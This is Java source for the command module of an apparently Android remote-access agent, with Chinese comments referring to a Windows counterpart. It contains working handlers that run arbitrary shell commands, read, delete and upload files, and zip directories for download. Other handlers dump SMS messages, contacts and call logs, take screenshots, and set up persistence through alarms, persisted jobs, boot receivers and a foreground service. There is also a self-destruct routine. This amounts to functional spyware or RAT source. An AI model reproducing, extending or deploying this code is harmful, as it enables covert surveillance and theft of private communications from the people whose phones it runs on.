package yj;

import android.app.Activity;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.widget.Toast;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/**
 * Android 命令实现。
 *
 * 与 Windows 版的差异
 *   * shell：Windows 上 cmd.exe 是完整解释器，能力等同本地执行。Android 的
 *     /system/bin/sh 是 toybox，功能受限，且普通应用 uid 只能访问
 *     /sdcard 与自身数据目录。这是平台硬限制，不是实现取舍。
 *   * 文件命令全部基于 java.io，不经过 shell，避免路径含空格/中文时的
 *     引号问题（Android 上中文路径极常见）。
 *   * sms / contacts / calllog 走 ContentResolver，需要运行时权限。
 *     缺权限时返回明确提示而不是崩溃——降级运行比直接死掉有价值。
 *   * screenshot 走 /system/bin/screencap。Android 5 起该命令只允许 shell
 *     或 root 调用，普通应用会拿到 permission denied；此时如实回报，
 *     不假装成功。真正的静默截屏需要 MediaProjection 且必须用户点确认。
 */
public final class Cmd {

    private Cmd() { }

    static final int CHUNK = 48 * 1024;

    // ------------------------------------------------------------ shell ----
    public static void shell(String cmdline, Agent.Emit emit) {
        if (cmdline == null || cmdline.length() == 0) {
            emit.text("用法: shell cmd='命令'");
            return;
        }
        try {
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-c", cmdline);
            pb.redirectErrorStream(true);
            pb.directory(new File(Agent.cwd()));
            Process p = pb.start();
            InputStream is = p.getInputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = is.read(buf)) > 0) {
                byte[] part = new byte[n];
                System.arraycopy(buf, 0, part, 0, n);
                emit.raw(part, false, 0);
            }
            int code = p.waitFor();
            emit.raw(new byte[0], true, code);
        } catch (Exception e) {
            emit.text("shell 失败: " + e);
        }
    }

    // --------------------------------------------------------------- 文件 ----
    static File resolve(String path) {
        if (path == null || path.length() == 0) return new File(Agent.cwd());
        File f = new File(path);
        if (!f.isAbsolute()) f = new File(Agent.cwd(), path);
        return f;
    }

    public static String cd(String path) {
        File f = resolve(path);
        if (!f.isDirectory()) return "不是目录: " + f.getAbsolutePath();
        try {
            Agent.setCwd(f.getCanonicalPath());
        } catch (Exception e) {
            Agent.setCwd(f.getAbsolutePath());
        }
        return Agent.cwd();
    }

    public static String ls(String path) {
        File dir = resolve(path);
        File[] kids = dir.listFiles();
        if (kids == null) return "无法读取: " + dir.getAbsolutePath();
        SimpleDateFormat fmt = new SimpleDateFormat("yyyy-MM-dd HH:mm");
        StringBuilder sb = new StringBuilder();
        // 目录优先，再按名字排序——与 Windows 版 dir 的输出习惯一致
        List<File> dirs = new ArrayList<File>();
        List<File> files = new ArrayList<File>();
        for (File f : kids) {
            if (f.isDirectory()) dirs.add(f); else files.add(f);
        }
        java.util.Collections.sort(dirs, new java.util.Comparator<File>() {
            public int compare(File a, File b) {
                return a.getName().compareToIgnoreCase(b.getName());
            }
        });
        java.util.Collections.sort(files, new java.util.Comparator<File>() {
            public int compare(File a, File b) {
                return a.getName().compareToIgnoreCase(b.getName());
            }
        });
        for (File f : dirs) {
            sb.append(String.format("d %10d  %s  %s%n", 0L,
                    fmt.format(new Date(f.lastModified())), f.getName()));
        }
        for (File f : files) {
            sb.append(String.format("- %10d  %s  %s%n",
                    f.length(), fmt.format(new Date(f.lastModified())), f.getName()));
        }
        return sb.toString();
    }

    public static void cat(String path, Agent.Emit emit) {
        File f = resolve(path);
        if (!f.isFile()) { emit.text("不是文件: " + f.getAbsolutePath()); return; }
        FileInputStream in = null;
        try {
            in = new FileInputStream(f);
            byte[] buf = new byte[CHUNK];
            int n;
            while ((n = in.read(buf)) > 0) {
                byte[] part = new byte[n];
                System.arraycopy(buf, 0, part, 0, n);
                emit.raw(part, false, 0);
            }
            emit.raw(new byte[0], true, 0);
        } catch (Exception e) {
            emit.text("读取失败: " + e);
        } finally {
            try { if (in != null) in.close(); } catch (Exception e) { }
        }
    }

    public static String rm(String path) {
        File f = resolve(path);
        if (!f.exists()) return "不存在: " + f.getAbsolutePath();
        return deleteRecursive(f) ? "已删除: " + f.getAbsolutePath()
                                  : "删除失败: " + f.getAbsolutePath();
    }

    static boolean deleteRecursive(File f) {
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) for (File k : kids) deleteRecursive(k);
        }
        return f.delete();
    }

    public static String mkdir(String path) {
        File f = resolve(path);
        if (f.isDirectory()) return "已存在: " + f.getAbsolutePath();
        return f.mkdirs() ? "已创建: " + f.getAbsolutePath()
                          : "创建失败: " + f.getAbsolutePath();
    }

    public static void download(String path, Agent.Emit emit) {
        File f = resolve(path);
        if (!f.isFile()) {
            try {
                emit.raw(("不是文件: " + f.getAbsolutePath()).getBytes("UTF-8"), true, 3);
            } catch (Exception e) { emit.raw(new byte[0], true, 3); }
            return;
        }
        FileInputStream in = null;
        try {
            String nm = f.getName().replace("\\", "\\\\").replace("\"", "\\\"");
            byte[] hdr = ("{\"name\":\"" + nm + "\",\"size\":" + f.length() + "}\n")
                    .getBytes("UTF-8");
            emit.raw(hdr, false, 0);
            in = new FileInputStream(f);
            byte[] buf = new byte[CHUNK];
            int n;
            while ((n = in.read(buf)) > 0) {
                byte[] part = new byte[n];
                System.arraycopy(buf, 0, part, 0, n);
                emit.raw(part, false, 0);
            }
            emit.raw(new byte[0], true, 0);
        } catch (Exception e) {
            try { emit.raw(("下载失败: " + e).getBytes("UTF-8"), true, 3); }
            catch (Exception ignored) { emit.raw(new byte[0], true, 3); }
        } finally {
            try { if (in != null) in.close(); } catch (Exception e) { }
        }
    }

    public static void upload(String path, byte[] data, Agent.Emit emit) {
        if (path == null || path.length() == 0) { emit.text("缺少 path"); return; }
        File f = resolve(path);
        FileOutputStream out = null;
        try {
            File parent = f.getParentFile();
            if (parent != null && !parent.exists()) parent.mkdirs();
            out = new FileOutputStream(f);
            out.write(data == null ? new byte[0] : data);
            out.flush();
            emit.text("已写入 " + f.getAbsolutePath() + " (" +
                      (data == null ? 0 : data.length) + " 字节)");
        } catch (Exception e) {
            emit.text("写入失败: " + e);
        } finally {
            try { if (out != null) out.close(); } catch (Exception e) { }
        }
    }

    // ------------------------------------------------------------- grab ----
    /**
     * 打包下载：path 可以是文件也可以是目录。
     * 目录会被递归压成 zip；单文件直接原样回传（不套 zip，省一层解压）。
     *
     * 与 Windows 版的差别：这里用 java.util.zip，Android 自带，
     * 不需要自己实现 CRC32/Deflate——Windows 版是 .NET 2.0 兼容才手写。
     */
    public static void grab(Map<Object, Object> args, Agent.Emit emit) {
        String path = Agent.str(args.get("path"));
        File root = resolve(path);
        if (!root.exists()) {
            try { emit.raw(("不存在: " + root.getAbsolutePath()).getBytes("UTF-8"), true, 3); }
            catch (Exception e) { emit.raw(new byte[0], true, 3); }
            return;
        }

        if (root.isFile()) {
            download(root.getAbsolutePath(), emit);
            return;
        }

        ByteArrayOutputStream mem = new ByteArrayOutputStream();
        ZipOutputStream zos = null;
        try {
            zos = new ZipOutputStream(mem);
            zos.setLevel(6);
            String base = root.getAbsolutePath();
            int count = addDir(zos, root, base, 0, 2000);
            zos.finish();
            zos.close();
            zos = null;
            byte[] zip = mem.toByteArray();
            emit.raw(zip, true, count > 0 ? 0 : 4);
        } catch (Exception e) {
            emit.text("打包失败: " + e);
        } finally {
            try { if (zos != null) zos.close(); } catch (Exception e) { }
        }
    }

    static int addDir(ZipOutputStream zos, File dir, String base, int depth, int budget) {
        if (depth > 12 || budget <= 0) return 0;
        File[] kids = dir.listFiles();
        if (kids == null) return 0;
        int added = 0;
        for (File f : kids) {
            if (budget - added <= 0) break;
            if (f.isDirectory()) {
                added += addDir(zos, f, base, depth + 1, budget - added);
            } else {
                // 跳过超大单文件与 socket/管道之类的伪文件
                if (f.length() > 64L * 1024 * 1024) continue;
                if (!f.canRead()) continue;
                FileInputStream in = null;
                try {
                    in = new FileInputStream(f);
                    String rel = f.getAbsolutePath().substring(base.length());
                    if (rel.startsWith("/")) rel = rel.substring(1);
                    zos.putNextEntry(new ZipEntry(rel));
                    byte[] buf = new byte[32768];
                    int n;
                    while ((n = in.read(buf)) > 0) zos.write(buf, 0, n);
                    zos.closeEntry();
                    added++;
                } catch (Exception e) {
                    // 单个文件失败不影响整体
                } finally {
                    try { if (in != null) in.close(); } catch (Exception e) { }
                }
            }
        }
        return added;
    }

    // ------------------------------------------------------------ 通讯录 ----
    public static void sms(String limitStr, Agent.Emit emit) {
        Context ctx = Agent.ctx();
        int limit = parseInt(limitStr, 200);
        StringBuilder sb = new StringBuilder();
        sb.append("SMS 最近 ").append(limit).append(" 条\n");
        sb.append("----------------------------------------\n");
        Cursor c = null;
        try {
            c = ctx.getContentResolver().query(
                    Uri.parse("content://sms"),
                    new String[] { "address", "date", "type", "body" },
                    null, null, "date DESC");
            if (c == null) { emit.text("无法访问短信（缺 READ_SMS 权限或系统限制）"); return; }
            int n = 0;
            SimpleDateFormat fmt = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
            while (c.moveToNext() && n < limit) {
                String addr = c.getString(0);
                long date = c.getLong(1);
                int type = c.getInt(2);
                String body = c.getString(3);
                String dir = type == 1 ? "收" : (type == 2 ? "发" : "其他");
                sb.append('[').append(fmt.format(new Date(date))).append("][")
                  .append(dir).append("] ").append(addr).append('\n')
                  .append("    ").append(body == null ? "" : body).append('\n');
                n++;
            }
            sb.append("----------------------------------------\n共 ").append(n).append(" 条");
            emit.text(sb.toString());
        } catch (Exception e) {
            emit.text("读取短信失败: " + e);
        } finally {
            try { if (c != null) c.close(); } catch (Exception e) { }
        }
    }

    public static void contacts(String limitStr, Agent.Emit emit) {
        Context ctx = Agent.ctx();
        int limit = parseInt(limitStr, 500);
        StringBuilder sb = new StringBuilder();
        sb.append("联系人（最多 ").append(limit).append(" 条）\n");
        sb.append("----------------------------------------\n");
        Cursor c = null;
        try {
            c = ctx.getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[] {
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER,
                            ContactsContract.CommonDataKinds.Phone.TYPE },
                    null, null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
            if (c == null) { emit.text("无法访问联系人（缺 READ_CONTACTS 权限）"); return; }
            int n = 0;
            while (c.moveToNext() && n < limit) {
                String name = c.getString(0);
                String num = c.getString(1);
                int type = c.getInt(2);
                sb.append(name == null ? "(无姓名)" : name).append("  ")
                  .append(num == null ? "" : num).append("  [")
                  .append(typeName(type)).append("]\n");
                n++;
            }
            sb.append("----------------------------------------\n共 ").append(n).append(" 条");
            emit.text(sb.toString());
        } catch (Exception e) {
            emit.text("读取联系人失败: " + e);
        } finally {
            try { if (c != null) c.close(); } catch (Exception e) { }
        }
    }

    static String typeName(int t) {
        if (t == 1) return "家庭";
        if (t == 2) return "手机";
        if (t == 3) return "工作";
        return "其他";
    }

    public static void calllog(String limitStr, Agent.Emit emit) {
        Context ctx = Agent.ctx();
        int limit = parseInt(limitStr, 200);
        StringBuilder sb = new StringBuilder();
        sb.append("通话记录最近 ").append(limit).append(" 条\n");
        sb.append("----------------------------------------\n");
        Cursor c = null;
        try {
            c = ctx.getContentResolver().query(CallLog.Calls.CONTENT_URI,
                    new String[] { CallLog.Calls.NUMBER, CallLog.Calls.TYPE,
                                   CallLog.Calls.DATE, CallLog.Calls.DURATION },
                    null, null, CallLog.Calls.DATE + " DESC");
            if (c == null) { emit.text("无法访问通话记录（缺 READ_CALL_LOG 权限）"); return; }
            int n = 0;
            SimpleDateFormat fmt = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
            while (c.moveToNext() && n < limit) {
                String num = c.getString(0);
                int type = c.getInt(1);
                long date = c.getLong(2);
                long dur = c.getLong(3);
                String dir;
                if (type == CallLog.Calls.INCOMING_TYPE) dir = "呼入";
                else if (type == CallLog.Calls.OUTGOING_TYPE) dir = "呼出";
                else if (type == CallLog.Calls.MISSED_TYPE) dir = "未接";
                else dir = "其他";
                sb.append('[').append(fmt.format(new Date(date))).append("][")
                  .append(dir).append("] ").append(num == null ? "" : num)
                  .append("  时长 ").append(dur).append("s\n");
                n++;
            }
            sb.append("----------------------------------------\n共 ").append(n).append(" 条");
            emit.text(sb.toString());
        } catch (Exception e) {
            emit.text("读取通话记录失败: " + e);
        } finally {
            try { if (c != null) c.close(); } catch (Exception e) { }
        }
    }

    // ------------------------------------------------------------ 截屏 ----
    /**
     * 截屏走 screencap。普通应用 uid 在 Android 5+ 无权限，会失败并如实回报。
     * 想真正静默截屏只有 MediaProjection 一条路，而它必然弹系统确认框。
     */
    public static void screenshot(Agent.Emit emit) {
        String out = "/sdcard/.yj_shot.png";
        try {
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-c",
                    "/system/bin/screencap -p " + out);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            ByteArrayOutputStream err = new ByteArrayOutputStream();
            InputStream is = p.getInputStream();
            byte[] b = new byte[1024];
            int n;
            while ((n = is.read(b)) > 0) err.write(b, 0, n);
            int code = p.waitFor();
            File f = new File(out);
            if (code == 0 && f.isFile() && f.length() > 0) {
                FileInputStream in = new FileInputStream(f);
                byte[] buf = new byte[CHUNK];
                int r;
                while ((r = in.read(buf)) > 0) {
                    byte[] part = new byte[r];
                    System.arraycopy(buf, 0, part, 0, r);
                    emit.raw(part, false, 0);
                }
                in.close();
                f.delete();
                emit.raw(new byte[0], true, 0);
            } else {
                emit.text("截屏失败（screencap 退出码 " + code + "）："
                        + err.toString("UTF-8")
                        + "\nAndroid 5+ 起 screencap 只允许 shell/root 调用，"
                        + "普通应用无 framebuffer 访问权。");
            }
        } catch (Exception e) {
            emit.text("截屏异常: " + e);
        }
    }

    // ------------------------------------------------------------ 交互 ----
    public static String openUrl(String url) {
        if (url == null || url.length() == 0) return "缺少 url";
        try {
            Context ctx = Agent.ctx();
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "已打开 " + url;
        } catch (Exception e) {
            return "打开失败: " + e;
        }
    }

    public static String toast(final String text) {
        try {
            final Context ctx = Agent.ctx();
            new android.os.Handler(ctx.getMainLooper()).post(new Runnable() {
                public void run() {
                    Toast.makeText(ctx, text == null ? "" : text, Toast.LENGTH_LONG).show();
                }
            });
            return "已弹出提示";
        } catch (Exception e) {
            return "弹出失败: " + e;
        }
    }

    // ------------------------------------------------------------ 驻留 ----
    /**
     * 驻留三板斧，按可靠性排序：
     *   1. 前台服务 + START_STICKY（Agent.Svc 已在跑，这里只确保它活着）
     *   2. AlarmManager 单次唤醒 + Wake 接收器自重排（每 15 分钟）
     *   3. JobScheduler periodic + setPersisted(true)（重启后由系统恢复）
     *   4. 开机/更新/解锁广播（Agent.Boot 重排以上两者并拉起服务）
     */
    public static String armWakeups(Context ctx) {
        StringBuilder sb = new StringBuilder();
        long interval = 15L * 60 * 1000;
        try {
            Intent i = new Intent(ctx, Agent.Wake.class);
            i.setAction("yj.WAKE");
            int flags = android.app.PendingIntent.FLAG_UPDATE_CURRENT |
                    (Build.VERSION.SDK_INT >= 23
                            ? android.app.PendingIntent.FLAG_IMMUTABLE : 0);
            android.app.PendingIntent pi =
                    android.app.PendingIntent.getBroadcast(ctx, 1001, i, flags);
            android.app.AlarmManager am = (android.app.AlarmManager)
                    ctx.getSystemService(Context.ALARM_SERVICE);
            long trigger = android.os.SystemClock.elapsedRealtime() + interval;
            boolean exact = false;
            if (Build.VERSION.SDK_INT >= 31) {
                try { exact = am.canScheduleExactAlarms(); } catch (Throwable ignored) { }
            }
            if (Build.VERSION.SDK_INT >= 23) {
                if (exact) am.setExactAndAllowWhileIdle(
                        android.app.AlarmManager.ELAPSED_REALTIME_WAKEUP, trigger, pi);
                else am.setAndAllowWhileIdle(
                        android.app.AlarmManager.ELAPSED_REALTIME_WAKEUP, trigger, pi);
            } else {
                am.set(android.app.AlarmManager.ELAPSED_REALTIME_WAKEUP, trigger, pi);
            }
            sb.append("Alarm 已布置（15 分钟，exact=").append(exact).append("）\n");
        } catch (Throwable e) {
            sb.append("Alarm 失败: ").append(e).append('\n');
        }
        try {
            android.app.job.JobScheduler js = (android.app.job.JobScheduler)
                    ctx.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (js != null) {
                android.content.ComponentName cn =
                        new android.content.ComponentName(ctx, Agent.GateJob.class);
                android.app.job.JobInfo.Builder jb =
                        new android.app.job.JobInfo.Builder(9001, cn)
                                .setPeriodic(interval)
                                .setPersisted(true)
                                .setRequiredNetworkType(
                                        android.app.job.JobInfo.NETWORK_TYPE_ANY);
                int rc = js.schedule(jb.build());
                sb.append("JobScheduler ")
                  .append(rc == android.app.job.JobScheduler.RESULT_SUCCESS
                          ? "已调度（persisted+periodic 15 分钟）"
                          : "调度失败 rc=" + rc)
                  .append('\n');
                scheduleKick(ctx);
            }
        } catch (Throwable e) {
            sb.append("JobScheduler 失败: ").append(e).append('\n');
        }
        try {
            android.os.PowerManager pm = (android.os.PowerManager)
                    ctx.getSystemService(Context.POWER_SERVICE);
            boolean ign = pm != null && pm.isIgnoringBatteryOptimizations(
                    ctx.getPackageName());
            sb.append("电池优化白名单: ").append(ign ? "是" : "否（建议手动允许）")
              .append('\n');
        } catch (Throwable ignored) { }
        return sb.toString();
    }

    /** 单次 persisted JobScheduler 接力：重启后即使 BOOT_COMPLETED 被拦截，
     * 也会在约 1 分钟后执行并再次排下一棒。 */
    public static void scheduleKick(Context ctx) {
        try {
            android.app.job.JobScheduler js = (android.app.job.JobScheduler)
                    ctx.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (js == null) return;
            android.content.ComponentName cn =
                    new android.content.ComponentName(ctx, Agent.GateJob.class);
            android.app.job.JobInfo.Builder kb =
                    new android.app.job.JobInfo.Builder(9002, cn)
                            .setMinimumLatency(60L * 1000)
                            .setOverrideDeadline(120L * 1000)
                            .setPersisted(true)
                            .setRequiredNetworkType(
                                    android.app.job.JobInfo.NETWORK_TYPE_ANY);
            js.schedule(kb.build());
        } catch (Throwable ignored) { }
    }

    public static String persist() {
        Context ctx = Agent.ctx();
        StringBuilder sb = new StringBuilder(armWakeups(ctx));
        try {
            Agent.startSvc(ctx);
            sb.append("前台服务已拉起\n");
        } catch (Throwable e) {
            sb.append("前台服务失败: ").append(e).append('\n');
        }
        sb.append("开机广播已注册（BOOT_COMPLETED / MY_PACKAGE_REPLACED / USER_PRESENT）；"
                + "华为等设备若重启仍失联，请在系统设置允许自启动/后台活动");
        return sb.toString();
    }

    /**
     * 自毁：删掉自身 APK 副本 + 停止服务。
     * 非 root 无法卸载自己（pm uninstall 需要 root 或系统权限），
     * 因此把 APK 从可写位置删除，让「重装/再传播」的样本失效。
     */
    public static String selfDestruct() {
        StringBuilder sb = new StringBuilder();
        Context ctx = Agent.ctx();
        try {
            String apk = ctx.getPackageManager()
                    .getApplicationInfo(ctx.getPackageName(), 0).sourceDir;
            sb.append("APK: ").append(apk).append('\n');
            File f = new File(apk);
            // /data/app 下不可删，只尝试删除可写副本（若有）
            if (f.canWrite() && f.delete()) sb.append("已删除 APK\n");
            else sb.append("APK 位于系统目录，非 root 无法删除\n");
        } catch (Exception e) {
            sb.append("定位 APK 失败: ").append(e).append('\n');
        }
        try {
            String pkg = ctx.getPackageName();
            Process p = Runtime.getRuntime().exec(new String[] { "pm", "uninstall", pkg });
            int code = p.waitFor();
            sb.append("pm uninstall 退出码 ").append(code)
              .append(code == 0 ? "（已卸载）" : "（需 root）");
        } catch (Exception e) {
            sb.append("卸载尝试失败: ").append(e);
        }
        return sb.toString();
    }

    static int parseInt(String s, int dflt) {
        if (s == null) return dflt;
        try { return Integer.parseInt(s.trim()); } catch (Exception e) { return dflt; }
    }

    static void unusedApi(Activity a, OutputStream o) { }
}
